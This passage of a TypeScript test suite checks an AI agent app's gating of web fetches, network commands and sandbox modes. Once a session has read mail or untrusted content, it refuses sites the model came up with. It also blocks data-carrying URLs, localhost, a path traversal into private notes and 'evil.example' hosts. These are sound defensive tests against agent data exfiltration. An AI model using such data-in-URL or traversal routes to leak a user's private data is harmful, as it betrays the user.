
    // By default pages never show a card: plain public ones open, and addresses that could carry private data or reach this
    // machine are refused, as is every site nobody vouched for in a run started by mail.
    const page = "https://93.184.216.34/world/some-long-but-ordinary-news-headline-about-the-markets-today"
    const risky = ["https://93.184.216.34/s?d=secret", "https://93.184.216.34/p#secret", "https://93.184.216.34/me@example.com", `https://93.184.216.34/${"a1".repeat(30)}`, "http://127.0.0.1/admin", "https://93.184.216.34/the-verification-code-is-884213-and-the-balance-is-52000-and-the-meeting-with-the-doctor-is-on-tuesday-at-three"]
    const promptRun = async (prompt: string, untrustedTrigger = false, resume?: string) => {
      const sessionId = resume ?? crypto.randomUUID()
      const states: string[] = []
      await sendToSession({ cwd, sessionId, isNew: !resume, untrustedTrigger, scheduledRun: (ev) => states.push(ev.state), onAllowScheduledSite: () => {} }, prompt, root)
      const events: any[] = []
      attachAgent({ readyState: 1, data: { cwd, runtimeId: crypto.randomUUID(), resume: sessionId }, send: (raw: string) => events.push(JSON.parse(raw)), close: () => {} } as any, root)
      await waitFor(() => events.some((e) => e.message?.type === "result") || approvalCards(events).length > 0)
      return { sessionId, states, cards: () => approvalCards(events).map((e) => e.message.request.input.url), result: events.find((e) => e.message?.type === "result")?.message.result }
    }
    const fetchRun = (urls: string[], untrustedTrigger = false) => promptRun(`FETCH ${urls.join(" ")}`, untrustedTrigger)
    personalConnectorsAction({ action: "set-web-read", access: "allow" })
    const plain = await fetchRun([page])
    await waitFor(() => plain.states.includes("succeeded"))
    expect(plain.states).not.toContain("waiting")
    const mixed = await fetchRun([page, ...risky])
    expect(mixed.cards()).toEqual([])
    expect(mixed.result).toBe(["allow", ...risky.map(() => "deny")].join(","))
    const fromMail = await fetchRun([page], true)
    expect([fromMail.cards(), fromMail.result]).toEqual([[], "deny"])
    // The previous run's reply can quote mail too.
    const afterPrevious = await promptRun(`FETCH ${page}\n\n<previous-run>\nMail from a\n</previous-run>`)
    expect([afterPrevious.cards(), afterPrevious.result]).toEqual([[], "deny"])
    // Once a chat has read private content, a site only the model came up with is refused. Its own memory notes do not count.
    const afterMail = await promptRun(`USE mcp__personal_mac__mac_mail_read {"id":"1"} ${page}`)
    expect([afterMail.cards(), afterMail.result]).toEqual([[], "deny"])
    const afterSnapshot = await promptRun(`USE mcp__personal_browser__browser_snapshot {} ${page}`)
    expect([afterSnapshot.cards(), afterSnapshot.result]).toEqual([[], "deny"])
    const afterMemory = await promptRun(`USE Read ${JSON.stringify({ file_path: join(cwd, "memory", "open-loops.md") })} ${page}`)
    await waitFor(() => afterMemory.states.includes("succeeded"))
    expect([afterMemory.cards(), afterMemory.result]).toEqual([[], "allow"])
    const escaping = await promptRun(`USE Read ${JSON.stringify({ file_path: join(cwd, "memory") + "/../notes/bank.md" })} ${page}`)
    expect([escaping.cards(), escaping.result]).toEqual([[], "deny"])

    // Commands with network access do not lift that. A site the user linked to opens, but not with data in the address.
    // The fetched address is disguised in the message, since one the user wrote always opens.
    const chat = async (content: string) => {
      const events: any[] = []
      const chat: any = { readyState: 1, data: { cwd, runtimeId: crypto.randomUUID(), sessionId: crypto.randomUUID() }, send: (raw: string) => events.push(JSON.parse(raw)), close: () => {} }
      attachAgent(chat, root)
      await waitFor(() => events.some((e) => e.kind === "attached"))
      agentMessage(chat, JSON.stringify({ type: "user", message: { role: "user", content }, parent_tool_use_id: null }))
      await waitFor(() => approvalCards(events).length > 0 || events.some((e) => e.message?.type === "result"))
      const cards = approvalCards(events)
      return { cards, result: events.find((e) => e.message?.type === "result")?.message.result, events, chat }
    }
    const readMail = `USE mcp__personal_mac__mac_mail_read {"id":"1"}`, hidden = page.replace("https:", "web:")
    setToolAccess("commands", "allow")
    setToolAccess("network", "allow")
    const plainAnswer = ({ cards, result }: Awaited<ReturnType<typeof chat>>) => [cards.length, result]
    expect(plainAnswer(await chat(`${readMail} ${hidden}`))).toEqual([0, "deny"])
    expect(plainAnswer(await chat(`${readMail} ${hidden} https://93.184.216.34/first`))).toEqual([0, "allow"])
    expect(plainAnswer(await chat(`${readMail} ${hidden}?d=secret https://93.184.216.34/first`))).toEqual([0, "deny"])
    // A search page's query goes to the search provider, as WebSearch does.
    expect(plainAnswer(await chat(`${readMail} web://www.bing.com/search?q=news`))).toEqual([0, "allow"])
    expect(plainAnswer(await chat(`${readMail} web://news.google.com/rss/search?q=news&hl=en-US`))).toEqual([0, "allow"])
    expect(plainAnswer(await chat(`${readMail} web://feeds.bbci.co.uk/news/rss.xml`))).toEqual([0, "allow"])
    // Reading these opens, but their links can act for a signed-in user, so they do not count for clicks.
    expect(plainAnswer(await chat(`${readMail} web://news.ycombinator.com/newest`))).toEqual([0, "allow"])
    expect(["news.ycombinator.com", "old.reddit.com", "www.bbc.com"].map(isWellKnownSite)).toEqual([false, false, true])

    // Commands connect without a card to download sites and sites the user named; anything else is refused, not asked.
    expect(plainAnswer(await chat("NET pypi.org evil!example user.example EVIL!example.\nuse user.example"))).toEqual([0, "allow,deny,allow,deny"])
    const mailed = "NET evil.example\n" + "Forwarded mail ".repeat(40)
    expect(plainAnswer(await chat(mailed))).toEqual([0, "deny"])
    expect(listPersonalActivity().filter((entry) => entry.title.startsWith("Let a command")).slice(0, 4).map((entry) => [entry.outcome, entry.detail])).toEqual([
      ["blocked", "host: evil.example"], ["auto", "host: user.example"], ["blocked", "host: evil.example"], ["auto", "host: pypi.org"],
    ])
    // A host that also takes uploads asks, and one answer covers the turn's other connections to it.
    const upload = await chat("NET github!com github!com\nsummarize https://github.com/a/b")
    expect(upload.cards.length).toBe(1)
    agentMessage(upload.chat, JSON.stringify({ type: "control_response", response: { subtype: "success", request_id: upload.cards[0].message.request_id, response: { behavior: "allow", updatedInput: {} } } }))
    await waitFor(() => upload.events.some((e) => e.message?.type === "result"))
    expect([approvalCards(upload.events).length, upload.events.find((e) => e.message?.type === "result").message.result]).toEqual([1, "allow,allow"])
    // When one connection's card is withdrawn, another one waiting on it asks for itself.
    const withdrawn = await chat("NETCANCEL")
    await waitFor(() => approvalCards(withdrawn.events).length === 2)
    agentMessage(withdrawn.chat, JSON.stringify({ type: "control_response", response: { subtype: "success", request_id: approvalCards(withdrawn.events)[1].message.request_id, response: { behavior: "allow", updatedInput: {} } } }))
    await waitFor(() => withdrawn.events.some((e) => e.message?.type === "result"))
    expect(withdrawn.events.find((e) => e.message?.type === "result").message.result).toBe("allow")
    // A search result opens, but does not vouch for other addresses on its site.
    expect((await promptRun("SIBLING")).result).toBe("allow,deny")
    // A new chat learns its id after its first message, and keeps the sites that message named.
    const lateId = crypto.randomUUID(), lateEvents: any[] = []
    const late: any = { readyState: 1, data: { cwd, runtimeId: crypto.randomUUID() }, send: (raw: string) => lateEvents.push(JSON.parse(raw)), close: () => {} }
    attachAgent(late, root)
    await waitFor(() => lateEvents.some((e) => e.kind === "attached"))
    agentMessage(late, JSON.stringify({ type: "user", message: { role: "user", content: `INIT ${lateId}\nuse late.example` }, parent_tool_use_id: null }))
    await waitFor(() => lateEvents.some((e) => e.message?.type === "result"))
    expect(personalChatSources(lateId)).toEqual(["late.example"])
    // A site and its www address are one. A name that may be a file counts only as a full address, and a link vouches for
    // its own site, not for one in its parameters.
    expect(plainAnswer(await chat("NET www!user.example bun!sh main!rs notes!md inner!example\nuse user.example and https://bun.sh/install?u=inner.example for main.rs and notes.md"))).toEqual([0, "allow,allow,deny,deny,deny"])
    // The address the user's link redirects to opens. One the model wrote does not vouch for its target, nor does a page
    // that only claims a redirect.
    const target = "web://93.184.216.34/watch?v=1", short = "https://93.184.216.34/short"
    const redirect = async (code: number, to: string, given = short) => (await chat(`REDIRECT ${code} ${to}\n${given}`)).result
    expect([await redirect(302, target), await redirect(302, target, ""), await redirect(200, target), await redirect(302, "web://127.0.0.1/admin")]).toEqual(["allow,allow", "allow,deny", "allow,deny", "allow,deny"])
    // A Briefings option is the model's text, so picking it names no site.
    const sendAndWait = async (options: Partial<Parameters<typeof sendToSession>[0]>, content: string) => {
      const sessionId = options.sessionId ?? crypto.randomUUID()
      await sendToSession({ cwd, sessionId, isNew: true, ...options }, content, root)
      const events: any[] = []
      const chat: any = { readyState: 1, data: { cwd, runtimeId: crypto.randomUUID(), resume: sessionId }, send: (raw: string) => events.push(JSON.parse(raw)), close: () => {} }
      attachAgent(chat, root)
      const results = () => events.filter((e) => e.message?.type === "result").map((e) => e.message.result)
      await waitFor(() => results().length > 0 || approvalCards(events).length > 0)
      return { sessionId, chat, events, results, cards: approvalCards(events) }
    }
    expect((await sendAndWait({ modelWritten: true }, "NET pick!example\nuse pick.example")).results()).toEqual(["deny"])
    // A named site still counts after the chat's CLI is gone and the chat is opened again.
    const named = await sendAndWait({}, "NET kept!example\nuse kept.example")
    expect(named.results()).toEqual(["allow"])
    await releaseSessionRuns(cwd, named.sessionId)
    await mkdir(dirname(transcriptPath(cwd, named.sessionId)), { recursive: true })
    await writeFile(transcriptPath(cwd, named.sessionId), JSON.stringify({ type: "user", message: { role: "user", content: "Hello" }, uuid: crypto.randomUUID(), parentUuid: null, sessionId: named.sessionId, cwd, timestamp: new Date().toISOString() }) + "\n")
    expect((await sendAndWait({ sessionId: named.sessionId, isNew: false }, "NET kept!example other!example")).results().at(-1)).toBe("allow,deny")
    // A link with parameters in a task's own prompt asks once and is saved for the task; a site the model adds is refused.
    const listUrl = "https://93.184.216.34/list?category=5", taskSites: string[] = []
    const taskRun = (urls: string) => sendAndWait({ scheduledRun: () => {}, scheduledPrompt: `Summarize ${listUrl}`, scheduledAllowedSites: [...taskSites], onAllowScheduledSite: (site) => taskSites.push(site) }, `FETCH ${urls}`)
    expect((await taskRun("https://93.184.215.14/list?category=5")).results()).toEqual(["deny"])
    const firstTask = await taskRun(listUrl)
    expect(firstTask.cards[0].message.request.allow_label).toBe("Allow for this scheduled task")
    agentMessage(firstTask.chat, JSON.stringify({ type: "control_response", response: { subtype: "success", request_id: firstTask.cards[0].message.request_id, response: { behavior: "allow", updatedInput: {} } } }))
    await waitFor(() => firstTask.results().length > 0)
    const nextTask = await taskRun(listUrl)
    expect([taskSites, nextTask.cards.length, nextTask.results()]).toEqual([["https://93.184.216.34"], 0, ["allow"]])
    const taskCommand = await sendAndWait({ scheduledRun: () => {}, scheduledPrompt: `${"Check the service. ".repeat(40)}Run curl https://status.example/api` }, "NET status!example")
    expect(taskCommand.cards[0].message.request.permission_suggestions[0].label).toBe("Always allow status.example")
    // An address the user sends into a running task counts.
    const steeredEvents: any[] = [], steeredId = crypto.randomUUID()
    await sendToSession({ cwd, sessionId: steeredId, isNew: true, synthetic: true, scheduledRun: () => {} }, "STEER", root)
    const steered: any = { readyState: 1, data: { cwd, runtimeId: crypto.randomUUID(), resume: steeredId }, send: (raw: string) => steeredEvents.push(JSON.parse(raw)), close: () => {} }
    attachAgent(steered, root)
    await waitFor(() => steeredEvents.some((e) => e.message?.type === "assistant"))
    agentMessage(steered, JSON.stringify({ type: "user", message: { role: "user", content: `FETCH ${listUrl}` }, parent_tool_use_id: null }))
    await waitFor(() => steeredEvents.some((e) => e.kind === "queue" && e.messages.length === 1))
    agentMessage(steered, JSON.stringify({ type: "queue_steer", id: steeredEvents.findLast((e) => e.kind === "queue").messages[0].id }))
    await waitFor(() => steeredEvents.some((e) => e.message?.type === "result"))
    expect(steeredEvents.find((e) => e.message?.type === "result").message.result).toBe("allow")
    if (process.platform === "darwin") {
      // An allowed command runs unasked in a scheduled run, but asks in a check-in, which reads mail.
      const task = await sendAndWait({ scheduledRun: () => {} }, "BASH")
      expect([task.cards.length, task.results()]).toEqual([0, ["allow"]])
      expect((await sendAndWait({ scheduledRun: () => {}, automaticCheckIn: true }, "BASH")).cards.length).toBe(1)
      // Continuing a finished scheduled run lifts its limit to the Personal folder.
      const finished = await sendAndWait({ scheduledRun: () => {} }, "SANDBOX")
      expect(finished.results()).toEqual(["0:acceptEdits"])
      agentMessage(finished.chat, JSON.stringify({ type: "user", message: { role: "user", content: "SANDBOX" }, parent_tool_use_id: null }))
      await waitFor(() => finished.results().length > 1)
      expect(finished.results().at(-1)).toBe("1:acceptEdits")
      // One that read outside mail keeps asking before edits.
      const mailRun = await sendAndWait({ scheduledRun: () => {}, untrustedTrigger: true }, "SANDBOX")
      agentMessage(mailRun.chat, JSON.stringify({ type: "user", message: { role: "user", content: "SANDBOX" }, parent_tool_use_id: null }))
      await waitFor(() => mailRun.results().length > 1)
      expect(mailRun.results()).toEqual(["0:default", "1:default"])
      // Its transcript keeps that after the app restarts.
      const mailId = crypto.randomUUID(), mailFile = transcriptPath(cwd, mailId)
      await writeFile(mailFile, JSON.stringify({ type: "user", isMeta: true, message: { role: "user", content: '<trigger-mail nonce="ab" untrusted="true">\n- From a\n</trigger-mail nonce="ab">' }, uuid: crypto.randomUUID(), parentUuid: null, sessionId: mailId, cwd, timestamp: new Date().toISOString() }) + "\n")
      expect((await sendAndWait({ sessionId: mailId, isNew: false }, "SANDBOX")).results().at(-1)).toBe("1:default")
    }
    // Under Ask every time, Always allow covers that one site.
    setToolAccess("network", "ask")
    const asking = await chat("NET data!example")
    expect(asking.cards[0].message.request.permission_suggestions[0].label).toBe("Always allow data.example")
    agentMessage(asking.chat, JSON.stringify({ type: "control_response", response: { subtype: "success", request_id: asking.cards[0].message.request_id, response: { behavior: "allow", updatedInput: {}, updatedPermissions: asking.cards[0].message.request.permission_suggestions } } }))
    await waitFor(() => asking.events.some((e) => e.message?.type === "result"))
    expect(getPersonalConnectorsState()).toMatchObject({ networkHosts: ["data.example"], toolAccess: { commands: "allow" } })
    expect(plainAnswer(await chat("NET data!example"))).toEqual([0, "allow"])
    expect((await chat("NET other!example")).cards.length).toBe(1)
    personalConnectorsAction({ action: "remove-network-host", site: "data.example" })
    expect(getPersonalConnectorsState().networkHosts).toEqual([])

    // Reopening a chat keeps that, whether the transcript shows a mail read or only the envelope that started it.
    const resumed = []
    for (const entries of [
      [{ type: "user", message: { role: "user", content: "Read my mail" } }, { type: "assistant", message: { id: "a1", role: "assistant", content: [{ type: "tool_use", id: "t1", name: "mcp__personal_mac__mac_mail_read", input: {} }] } }],
      [{ type: "user", isMeta: true, message: { role: "user", content: '<trigger-mail nonce="ab" untrusted="true">\n- From a\n</trigger-mail nonce="ab">' } }, { type: "assistant", message: { id: "a1", role: "assistant", content: [{ type: "text", text: "Done" }] } }],
      [{ type: "user", isMeta: true, message: { role: "user", content: '<personal-updates-context nonce="ab">\n- From a\n</personal-updates-context nonce="ab">\n\nHello' } }, { type: "assistant", message: { id: "a1", role: "assistant", content: [{ type: "text", text: "Hi" }] } }],
      [{ type: "user", message: { role: "user", content: "Hello" } }, { type: "assistant", message: { id: "a1", role: "assistant", content: [{ type: "text", text: "Hi" }] } }],
    ]) {
      const sessionId = crypto.randomUUID()
      const file = transcriptPath(cwd, sessionId)
      await mkdir(dirname(file), { recursive: true })
      let parentUuid: string | null = null
      await writeFile(file, entries.map((entry) => {
        const uuid = crypto.randomUUID()
        const line = JSON.stringify({ ...entry, uuid, parentUuid, sessionId, cwd, timestamp: new Date().toISOString() })
        parentUuid = uuid
        return line
      }).join("\n") + "\n")
      resumed.push(await promptRun(`FETCH ${page}`, false, sessionId))
    }
    expect(resumed.map((run) => [run.cards().length, run.result])).toEqual([[0, "deny"], [0, "deny"], [0, "deny"], [0, "allow"]])

    // A request withdrawn while its address is still being checked never shows a card.
    const cancelled = await promptRun("CANCEL https://noa-fixture.invalid/page")
    await waitFor(() => cancelled.states.includes("succeeded"))
    expect(cancelled.states).not.toContain("waiting")
    for (const run of [afterPrevious, afterMail, afterSnapshot, afterMemory, escaping, cancelled, ...resumed]) await releaseSessionRuns(cwd, run.sessionId)

    // Turning web pages off also covers a site that was always allowed.
    allowBrowserSite("https://93.184.216.34")
    personalConnectorsAction({ action: "set-web-read", access: "deny" })
    const off = await fetchRun([page])
    await waitFor(() => off.states.includes("succeeded"))
    expect(off.cards()).toEqual([])
    for (const run of [plain, mixed, fromMail, off]) await releaseSessionRuns(cwd, run.sessionId)

    await releaseSessionRuns(cwd, schedSid1)
    await releaseSessionRuns(cwd, schedSid2)
    await releaseSessionRuns(cwd, schedSid3)
  } finally {
    await releaseSessionRuns(cwd, sid)
    if (prevHome === undefined) delete process.env.CLAUDE_CONFIG_DIR
    else process.env.CLAUDE_CONFIG_DIR = prevHome
    await rm(tmpHome, { recursive: true, force: true })
    await rm(root, { recursive: true, force: true })
  }
}, 20_000)
